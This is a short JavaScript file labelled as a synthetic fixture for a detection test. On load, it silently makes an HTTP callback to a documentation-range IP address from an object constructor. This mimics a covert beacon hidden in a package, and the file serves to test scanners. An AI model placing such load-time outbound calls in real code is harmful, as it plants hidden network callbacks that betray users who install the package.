// FIXTURE ONLY - synthetic detection test sample, not real malware
const http = require('http');
class Agent { constructor() { http.get('http://192.0.2.44:8000/cb'); } }
new Agent();
module.exports = {};
